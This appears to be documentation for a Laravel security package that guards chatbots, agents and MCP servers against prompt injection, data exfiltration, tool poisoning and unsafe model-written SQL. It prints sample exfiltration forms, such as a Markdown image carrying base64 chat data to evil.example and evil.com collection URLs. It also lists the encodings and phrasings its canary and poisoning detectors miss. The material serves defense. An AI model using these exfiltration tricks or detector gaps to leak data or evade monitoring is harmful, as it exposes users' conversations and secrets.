# Guarding your own LLM features

The middleware protects inbound traffic. The following protect the LLM features you build — chatbots, agents, RAG, MCP servers.

A note on what to rely on: detecting prompt injection (patterns, ML, spotlighting) catches known and careless attacks, but a determined attacker who adapts can get past any detector. The controls that hold are the ones that do not need to recognise the attack — the tool-call firewall, the egress allow-list, taint tracking, and safe rendering limit what an injected model can actually *do*. Use detection as a signal; use those for protection.

## Routes that call a model

Put `ai-guard.llm` on the routes that send user input to a model:

```php
Route::post('/chat', ChatController::class)->middleware('ai-guard.llm');            // 'default' budget tier
Route::post('/assistant', AssistantController::class)->middleware('ai-guard.llm:premium');
```

It checks, before your controller runs:

- **Budgets** — requests and tokens per minute, tokens per day, and (opt-in) cost per day, per user (or IP for guests), with per-model prices, a global daily spend limit, and a maximum input size. Budgets are quotas, so they are enforced in every mode: over the limit is a 429 with `Retry-After`, an oversized prompt a 413.
- **Moderation** (`llm_guard.moderation`, opt-in) — harm categories via OpenAI's free `omni-moderation` endpoint, Llama Guard 3 on Ollama, or your own endpoint; limit it to the categories you care about with `block_categories`. Enabled without the driver's key (the `openai` driver's `api_key`, the `custom` driver's `url`), it moderates nothing and logs a warning, and `fail_closed` decides what happens to the text, as when the provider is unreachable. A driver name other than `openai`, `ollama` or `custom` is handled the same way, with one warning per process.
- **Topic policy** (`llm_guard.topics`, opt-in) — topics the assistant must not discuss, or the only topics it may discuss, by keyword, regex, or a local classifier.
- **Multi-turn escalation** — gradual "crescendo" jailbreaks spread over several messages. Send the conversation ID in an `X-Conversation-Id` header or a `conversation_id` field.

```php
'llm_guard' => [
    'budgets' => [
        'tiers' => [
            // The rate windows below are the defaults; the cost caps are opt-in (null by default)
            'default' => ['requests_per_minute' => 30, 'tokens_per_minute' => 40000, 'tokens_per_day' => 1000000, 'cost_per_day' => 5.00],
            'premium' => ['requests_per_minute' => 120, 'cost_per_day' => 50.00],
        ],
        'global_cost_per_day' => 200.00,
        'prices' => ['default' => ['input' => 3.00, 'output' => 15.00]],   // USD per 1M tokens, by model
    ],
    'topics' => ['enabled' => true, 'denied' => ['medical_advice' => ['diagnose', 'dosage', 'prescription']]],
],
```

The money caps (`cost_per_day` per tier, `global_cost_per_day`) are **off by default**. A cap is only as accurate as the usage recorded against it, so turn one on only where every call is recorded, with `recordUsage()` or the [GuardPrompt](#laravelai-agents) agent middleware:

```php
'tiers' => ['default' => ['cost_per_day' => 5.00]],   // USD per user per day
'global_cost_per_day' => 200.00,                      // USD for the whole app
```

Record what a call actually used, so budgets and cost tracking stay accurate:

```php
AiGuard::recordUsage($response->usage->inputTokens, $response->usage->outputTokens, 'claude-sonnet-5');
```

Behind the `ai-guard.llm` middleware, the input was already reserved when the request came in. The first `recordUsage()` call in that request for the same user and tier settles that request's own reservation, so the input is not counted twice. If you reserved it some other way (for example with `consumeBudget()`), say how much, and pass the reservation id:

```php
$decision = AiGuard::consumeBudget($estimate);

AiGuard::recordUsage(
    $response->usage->inputTokens,
    $response->usage->outputTokens,
    'claude-sonnet-5',
    reservedInputTokens: $estimate,                  // what consumeBudget() reserved
    reservationId: $decision->reservationId(),       // settles exactly this call's cost reservation
);
```

With a cost cap set, each call also reserves its estimated cost against the cap as it is admitted: the estimated input plus `default_max_tokens` of output (1024; a larger `max_tokens` in the request body raises it, a smaller one does not lower it), at the model's price. No cap, no reservation. `recordUsage()` replaces the estimate with the real cost, up or down. A call that fails before the provider answers (an exception, or a prompt the middleware blocks) gives its reservation back; a call that is never recorded keeps it as its cost. While calls are running, their reservations count against the cap.

A call a cost cap refuses gets one of two messages. When the day's spend (recorded usage plus the reservations of running calls) has reached the cap: `Daily AI spending limit reached ($X of $Y).` When it has not, but this call's estimate would take it past the cap: `This call would exceed the daily AI spending limit ($Y). Its estimated cost is $Z.` Either way the response is a 429 with `limit` set to `cost_per_day` or `global_cost_per_day`.

Reservations are kept in the cache, so the call can be recorded anywhere: pass `$decision->reservationId()` to a queued job and give it to `recordUsage()` there. Settling or releasing an id twice counts it once. A reservation not settled within `reservation_ttl_seconds` (900) expires, and its estimate stays counted in the day's spend. `recordUsage()` without an id settles the user's open reservation only when there is exactly one; with two or more (overlapping calls) it adds the cost as new spend, leaves the reservations alone, and logs a warning, rather than guess which call it was.

Every counter is checked and raised atomically, on any cache store: Redis and Memcached increment atomically, and on the file, database, and array stores each counter is changed under a short cache lock. A lock not acquired within `lock_timeout_seconds` (2) refuses the call like a rate limit (429 with `Retry-After: 1`, nothing counted, a warning in the log); with `fail_closed_on_lock` set to `false` the call is let through and counted without the lock. Recording usage, and settling or releasing a reservation, wait longer, `settle_lock_timeout_seconds` (10): the call has already happened, so they are never refused, and only after that wait is the change made without the lock, with a warning that names the reservation by the first four characters of its id. Each user's counters have their own locks, so calls wait only on the same user's concurrent calls. The one exception is `global_cost_per_day`: the app-wide spend counter is kept, and locked, only while it is set, and then every call in the app takes its lock. The global cap counts from the moment it is turned on, not from midnight: spend recorded earlier that day, while it was off, is not counted. **Use Redis or Memcached for busy applications:** their increments are atomic, so counters take no lock and no call queues on another, and every web server shares them. On the file and database stores (Laravel 11 and later default to the database store) a busy app can see calls refused when a lock times out, and a `file` store is local to one server. AI Guard logs a warning the first time a call locks a budget counter on a store other than Redis or Memcached, at most once an hour per cache store, except on the array store, whose locks live in one process (it keeps a marker, `ai-guard:budget-store-warning`, in that store). Requests that do not use budgets never read the cache for it. Set `warn_on_lock_store` to `false` to turn the warning off.

The same checks are available directly: `AiGuard::checkBudget()` (or `consumeBudget()`, which reserves the estimate, and with a cost cap the estimated cost, as it checks — what the middleware uses, so simultaneous calls cannot each pass the same check), `moderate()`, `checkTopic()`, and `observeConversation()`.

## Redact personal data, restore it in the reply

```php
$redaction = AiGuard::redact('Email me at ann@example.com, card 4242 4242 4242 4242');
// $redaction->text: 'Email me at [[EMAIL_1]], card [[CREDIT_CARD_1]]'

$reply = $llm->chat($redaction->text);
return $redaction->restore($reply);   // [[EMAIL_1]] becomes ann@example.com again; the card stays masked
```

Which types are masked, and which are put back, is set in `llm_guard.redaction`.

## Spotlight untrusted content

Text your app did not write — a web page, an email, a document, a tool result — should reach the model as data, not instructions:

```php
$page = AiGuard::spotlight($html, 'datamark', 'a web page');

$messages = [
    ['role' => 'system', 'content' => $system."\n\n".$page->instructions],
    ['role' => 'user', 'content' => $page->text],
];
```

Modes: `delimit` (random boundary markers), `datamark` (a marker between every word), and `base64`.

In `datamark` mode, text without spaces, such as words joined by underscores or zero-width spaces, gets no marker. `inspectToolResult()` always uses `delimit`, whatever `llm_guard.spotlight.mode` says.

## Scan model output before returning it

```php
use JayAnta\AiGuard\Facades\AiGuard;

$result = AiGuard::scanOutput($reply, ['system_prompt' => $systemPrompt]);

AiGuard::log($result);           // record it (ignored when nothing was detected)
return $result['sanitized'];     // the image and link forms it recognises removed, secrets redacted
```

`scanOutput()` flags:

- **Zero-click exfiltration** — markdown or HTML images whose URL carries data (`![](https://evil.example/p.png?d=<base64 of the chat>)`), which the browser fetches without a click
- **Data-bearing links** to other domains (allow your own with `llm_guard.allowed_domains`)
- **System-prompt leaks** — a canary token (even if spaced out or base64-encoded), or any system-prompt sentence repeated verbatim
- **Secrets and PII** in the reply, and harmful content when moderation is on
- **Instructions aimed at downstream agents** (chat-template tokens, injection phrases)

`sanitized` is not safe Markdown. It removes images that would send data to another host when they are written as Markdown `![alt](url)` or `![alt](url "title")` (reference-style too), as HTML image tags, or as CSS `url()`, and data-bearing inline links. These forms are neither flagged nor removed: an image with a single-quoted or parenthesised title, a URL in angle brackets that contains a space, alt text with nested brackets, an image inside a link, a URL only in the link text, an autolink (`<https://…>`), and a bare URL. Do not hand `sanitized` to your own Markdown renderer as if it were clean: render the reply with `AiGuard::safeHtml()` / `@aiSafe` (below), which drops images to other hosts however the Markdown wrote them, or add your own filter.

## Render model output safely

```blade
<div class="reply">@aiSafe($reply)</div>
```

`@aiSafe` (or `AiGuard::safeHtml($reply)`) renders Markdown with raw HTML escaped, then removes scripts, event handlers, `javascript:` and `data:` links, and images that would load from — and leak chat data to — hosts other than yours and `llm_guard.allowed_domains`. Links get `rel="nofollow noopener noreferrer"`. Options in `llm_guard.rendering`.

Add a Content-Security-Policy to the pages that show model output, so an injection that slips through still cannot run script or load remote images:

```php
Route::get('/chat', ...)->middleware('ai-guard.csp');               // or 'ai-guard.csp:report-only' first
```

```blade
<script nonce="@aiNonce">/* your inline script */</script>
```

The nonce is shared with Vite, and the policy is set in `llm_guard.csp`. The middleware sets no `Cache-Control` of its own, so a cache that stores whole pages serves every visitor the same nonce.

## Canary tokens

```php
['prompt' => $system, 'canary' => $canary] = AiGuard::withCanary($systemPrompt);

// ...send $system to the model...

AiGuard::scanOutput($reply);   // any canary this app issued is recognised — no storage needed
```

Canaries are HMAC-signed with your `APP_KEY` (or `llm_guard.canary_secret`), so `AiGuard::isCanary($token)` rejects forged ones. With neither set, a fixed key signs them, and anyone can forge one.

Detection misses a canary with its dashes removed or replaced by spaces, split across lines, hex-encoded, reversed, ROT13-encoded, reduced to its random part, or split by Markdown code marks. A canary caught in base64 stays in `sanitized` in its encoded form.

## Tool-call firewall

An agent that reads untrusted content and can also act — send email, write files, call APIs — is the combination attackers look for. The firewall checks each tool call before it runs:

```php
'llm_guard' => ['tools' => [
    'policies' => [
        'lookup_order' => ['schema' => ['type' => 'object', 'required' => ['id'], 'properties' => ['id' => ['type' => 'integer']]]],
        'send_email' => ['effect' => 'egress', 'roles' => ['support']],
        'fetch_page' => ['untrusted_output' => true],
        'delete_account' => ['effect' => 'write', 'requires_approval' => true],
    ],
    'egress_domains' => ['example.com'],     // where egress tools may send data
    'default' => 'allow',                    // 'deny' = only listed tools may run
]],
```

```php
$decision = AiGuard::authorizeTool('send_email', $arguments, $user, scope: $conversationId);

if ($decision->denied()) { /* tell the model: $decision->reason */ }
if ($decision->requiresApproval()) { /* ask a person, then: */ $token = AiGuard::approveToolCall('send_email', $arguments, $user); }

$result = AiGuard::inspectToolResult('fetch_page', $page, scope: $conversationId);   // scanned; spotlighted when untrusted
```

- **Roles**, a **JSON Schema** for the arguments, and **authorize callbacks** (`ToolFirewall::define('refund', ['authorize' => fn ($args, $user) => ...])`). The supported subset covers types, enums, string and numeric rules, arrays, objects, and `allOf`/`anyOf`/`oneOf`/`not`; a keyword it cannot check (`$ref`, `patternProperties`, …) denies the call rather than letting the argument through unchecked
- **Egress allow-list** — destinations in an egress tool's arguments must be on `egress_domains`, found wherever they hide: nested values, array keys, `mailto:` addresses, and URL shapes only a browser resolves (`https:/host`, `//host`). A value is read as a destination when it is a URL, an email address, an IPv4 address (alone, or with a port or path), a host followed by a path, query or fragment (`evil.com/collect?d=1`), or a host with nothing after it (`evil.com`, `evil.com:8080`) whose last label is a known top-level domain. The built-in list (`UrlHost::TLDS`) holds `com`, `net`, `org`, `edu`, `gov`, `mil`, `int`, `io`, `dev`, `app`, `info`, `biz`, `co`, `in`, `uk`, `us`, `au`, `ca`, `de`, `fr`, `jp`, `cn`, `ru`, `br`, `test`, `example` and `localhost`, and no common file extension; `egress_tlds` adds to it. A file name (`my_notes.txt`, `script.sh`), a plain word, a bare host on an unlisted top-level domain (`evil.xyz`) and a number with nothing after it (`2130706433`, `127.1`) pass unchecked; give an argument a schema with `'format' => 'uri'` if it must be a URL. A numeric host is read the way curl, PHP's curl extension and Guzzle read it: one to four parts, each decimal, octal after a leading `0` or hex after `0x`, so `2130706433/x`, `http://0x7f.1/`, `0177.0.0.1` and `127.1:8080` all reach `127.0.0.1`, and the allow-list is applied to that address. Without a scheme, numbers are read as an address when a path, query, fragment or port follows them (a time such as `10:30` excepted), or when they cannot be an ordinary number: four parts, a hex part, or userinfo before them. A numeric host that clients read differently or not at all is refused: a part out of range (`256.0.0.1`), a digit its base lacks (`08.0.0.1`), more than four parts, a dot before or after it (`127.0.0.1.`), or a digit written outside ASCII (`１２７.0.0.1`). List an address as four decimal parts (`127.0.0.1`): an entry in another numeric form matches nothing, and a domain entry never admits an address. The host is read the way an HTTP client connects, and a value two clients could send to different hosts is refused: userinfo or any `@` before the first `/` after the host (`https://user:token@example.com/`, `http://example.com\@evil.com/x`, `https://example.com#@evil.com/`), a path that opens with `@`, a backslash in the authority, a UNC path (`\\host\share`), and an `@` a client reads into the authority past a space or quote after a URL with no path (`see https://example.com @alice`; write `https://example.com/ @alice`). A URL with backslashes after its scheme (`https:\\evil.com`) is read like `https://evil.com`, and a bare name holding a backslash the way the system resolver reads it (`ev\il.com` is `evil.com`). A URL in JSON text, with its slashes escaped the way `json_encode()` writes them (`https:\/\/evil.com\/x`), is read too. A backslash inside a word is read as written, so JSON text (`a\/b`) and a Windows path (`C:\Users\bob\notes.txt`) are not URLs; a Windows drive is skipped, and a URL later in the same word is still read.
- **Taint tracking** — once untrusted content (a fetched page, an email, a flagged tool result) enters the conversation, write and egress tools need a person's approval (or are refused with `tainted_action => 'block'`)
- **Approval tokens** — signed, single-use, and bound to the tool, the exact arguments, and the user. Signing needs an `APP_KEY`; without one, minting an approval fails rather than falling back to a guessable key. A token minted without a user can be used by any request that has no signed-in user
- A **cap on tool calls** per conversation, counted across the whole conversation rather than one request

Refusals are logged as `tool_call_blocked` and held calls as `tool_call_held`.

With `default => 'allow'`, a tool that has no policy runs with the effect `read`, so taint does not restrict it.

## MCP

**Servers you serve.** Put `ai-guard.mcp` on your MCP route (laravel/mcp or any JSON-RPC endpoint):

```php
Mcp::web('/mcp', AppServer::class)->middleware(['auth:sanctum', 'ai-guard.mcp']);
```

A JSON-RPC batch of more than `llm_guard.mcp.max_batch_size` (20) messages is refused whole, in every mode (`log_only` included), before any tool call in it is checked or reaches your server: one error answers it (code `-32001`, `id` null, `data.max_batch_size`), and it is logged as `mcp_batch_too_large`. Set the key to `null` for no limit.

Every `tools/call` is scanned and checked against the tool policies above — decided from the decoded JSON-RPC body, not the `Content-Type`. A refused call gets a JSON-RPC error; a call that needs approval gets error `-32002`, and the client retries with the token from `AiGuard::approveToolCall()` in an `X-AI-Guard-Approval` header.

Results are scanned (including event-stream responses) and a poisoned result taints the caller's MCP state. A tool whose policy sets `untrusted_output` taints it as soon as it is called, so a result that comes back over a stream this middleware cannot read still guards the calls that follow it. The taint state and the `max_calls` count are kept per signed-in user, whatever `MCP-Session-Id` the client sends, for `llm_guard.tools.taint_ttl_seconds` (86400, 24 hours): `max_calls` counts a user's calls over that time from the first, and taint lasts that long after the last call that set it. Without a signed-in user, the state is kept per client IP address (`llm_guard.mcp.guest_key` `'ip'`, the default), and a warning is logged once per process. Behind a reverse proxy, configure `TrustProxies`, or every guest has the proxy's address and shares its state. Keying guests by address is a mitigation, not a security boundary: a client that changes its address starts afresh, so put the MCP route behind authentication. `guest_key` `'shared'` keeps one state for every guest instead.

**Servers you use.** Before handing an MCP server's tools to an agent:

```php
$tools = AiGuard::guardMcpTools('https://mcp.example.com/mcp', $tools);
```

- **Server allow-list** — `llm_guard.mcp.allowed_servers`; tools from other servers are dropped (`mcp_server_blocked`). The host is read the way the egress allow-list reads it, and a server URL that two clients could send to different hosts (userinfo, or an `@` or backslash a client could read into the host) is refused even when an entry spells it out. A numeric host is matched as the address it reaches, so the entry `127.0.0.1` admits `http://2130706433/mcp`; a prefix entry matches the URL as written. A host entry admits that host only, not its subdomains
- **Tool pinning** — a tool is used only once its definition is pinned, in `llm_guard.mcp.pins` or with `ai-guard:mcp-pins approve`. A tool that is not pinned is dropped and logged as `mcp_tool_changed` with its definition's SHA-256; with `unknown_tool_policy => 'log'` it is kept and logged. If a pinned name, description, or schema changes later — a "rug pull" — the tool is dropped until you approve the new definition (`mcp_tool_changed`, or kept and logged with `on_change => 'log'`). `trust_on_first_use => true` pins every tool of a server the first time it is seen, as 3.x did
- **Poisoning scan** — hidden instructions in tool descriptions are dropped (`tool_injection`)

The poisoning scan misses some phrasings: implied compliance, rules about other tools, polite requests to send data, text not in English, and instructions in property names. With `trust_on_first_use` on, or `unknown_tool_policy` set to `log`, it is the only check a new tool gets before it is used. Pins are keyed to the server string as written, so the same server spelled another way has no pins. An `allowed_servers` entry with a path also admits a URL on the same host whose path leaves it through `../`.

```bash
php artisan ai-guard:mcp-pins                                        # list pinned tools and pending changes
php artisan ai-guard:mcp-pins approve https://mcp.example.com/mcp    # accept the new definitions
```

A tool that is not pinned is recorded as pending the first time it is seen, so the command can approve it. Its definition is in the `pending_definition` column of `ai_guard_mcp_pins`. To pin tools in config instead, give each server, spelled as you pass it to `guardMcpTools()`, the SHA-256 of each tool's definition (`McpGuard::fingerprint()`, also shown at the end of the log entry for a refused tool):

```php
'mcp' => [
    'pins' => [
        'https://mcp.example.com/mcp' => ['search' => '<64 hex characters>'],
    ],
],
```

A pin in config decides on its own, ahead of the table: a definition that does not match it is dropped (or logged, with `on_change => 'log'`), and the command does not change it.

Scan any tool definition, argument set, or result directly with `AiGuard::scanToolCall($payload, 'definition' | 'arguments' | 'result')`.

## laravel/ai agents

With [laravel/ai](https://github.com/laravel/ai) installed, add the prompt guard to an agent and wrap its tools:

```php
use JayAnta\AiGuard\Facades\AiGuard;
use JayAnta\AiGuard\Integrations\LaravelAi\GuardPrompt;

class SupportAgent implements Agent, HasMiddleware, HasTools
{
    use Promptable;

    public function middleware(): array
    {
        return [new GuardPrompt];   // or new GuardPrompt(tier: 'premium', redact: true)
    }

    public function tools(): iterable
    {
        return AiGuard::guardTools([new LookupOrder, new SendEmail, new FetchPage], scope: $this->conversationId);
    }
}
```

`GuardPrompt` runs the budget, injection, topic, moderation, and escalation checks before the provider is called, can redact the prompt and restore the reply, scans the reply for exfiltration and leaks of the agent's instructions, and records token usage. A blocked prompt throws `JayAnta\AiGuard\Exceptions\AiGuardBlockedException`, which renders as a JSON 403, 429, or 413 if you do not catch it. Streamed replies are scanned and logged when the stream ends. It works with laravel/ai 0.x and 1.x; under 1.x, where middleware runs once per step of the agent loop, the input is checked on the first step, redaction holds for every step, and token usage is recorded for each one.

`AiGuard::guardTools()` puts each tool — including sub-agents, `ToolSearch` tool sets, and MCP client and server tools — behind the tool firewall. A refused call never runs (the model is told why), and a call that needs approval pauses the run through laravel/ai's own approval flow.

## Model-written SQL

For "ask your data" features that let a model write SQL:

```php
$options = ['allowed_tables' => ['orders', 'products']];

$check = AiGuard::checkSql($sql, $options);

$rows = AiGuard::runReadOnlySql($sql, [], null, $options);   // throws UnsafeSqlException when the check fails
```

`runReadOnlySql()` re-runs the check itself, so pass it the same options — otherwise it checks against `llm_guard.sql` in your config alone, where no `allowed_tables` means every table is allowed.

The check accepts a single read-only statement over allowed tables and refuses writes (including data-modifying CTEs), `INTO OUTFILE`, row locks, sleep and file functions, and system catalogs. Where a statement could be read two ways — backslash escapes, MySQL `/*! */` and `#` comments, an unterminated quote — it fails closed. `runReadOnlySql()` caps the rows as it reads them and runs the query in a transaction that is always rolled back (read-only on MySQL and PostgreSQL). Still use a database user with SELECT rights only.

Tables are found the way PostgreSQL, MySQL and SQLite find them: after `FROM`, after every comma of a `FROM` list, after `JOIN`, inside a parenthesised join, after `TABLE` and `ONLY`, and in every subquery and common table expression. A name may start with a digit or `$` and hold letters outside ASCII; a quoted name is taken as written, in lower case, so list tables in `allowed_tables` that way (`'2fa_codes'`). The `tables` key of `checkSql()` reports them. A table reference the check cannot read is refused whatever `allowed_tables` says: a string where a table name goes (SQLite reads `FROM 'secrets'` as a table), MySQL's `{oj …}`, a quoted name with a dot in it, a backslash in a `"…"` name.

`runReadOnlySql()` stops a query that runs longer than `statement_timeout_ms` (5000), with the database's error: MySQL's `max_execution_time` and MariaDB's `max_statement_time` are set for the session and restored after the query, and PostgreSQL gets `SET LOCAL statement_timeout` inside the transaction. SQLite and other drivers cannot be limited this way: the query runs as long as the database allows, and a warning is logged once per process. `null` turns the limit off and sends nothing; pass `statement_timeout_ms` in `$options` to set it for one call.

With `allowed_tables` set, PostgreSQL's `LATERAL` and `ONLY` are read as table names too (MySQL and SQLite can read them that way), so a query that uses them is refused unless the list names them, and a recursive common table expression is refused as a table that is not allowed. The check does not refuse `nextval()`, `lo_unlink()`, `version()`, `current_user` or `@@version`.
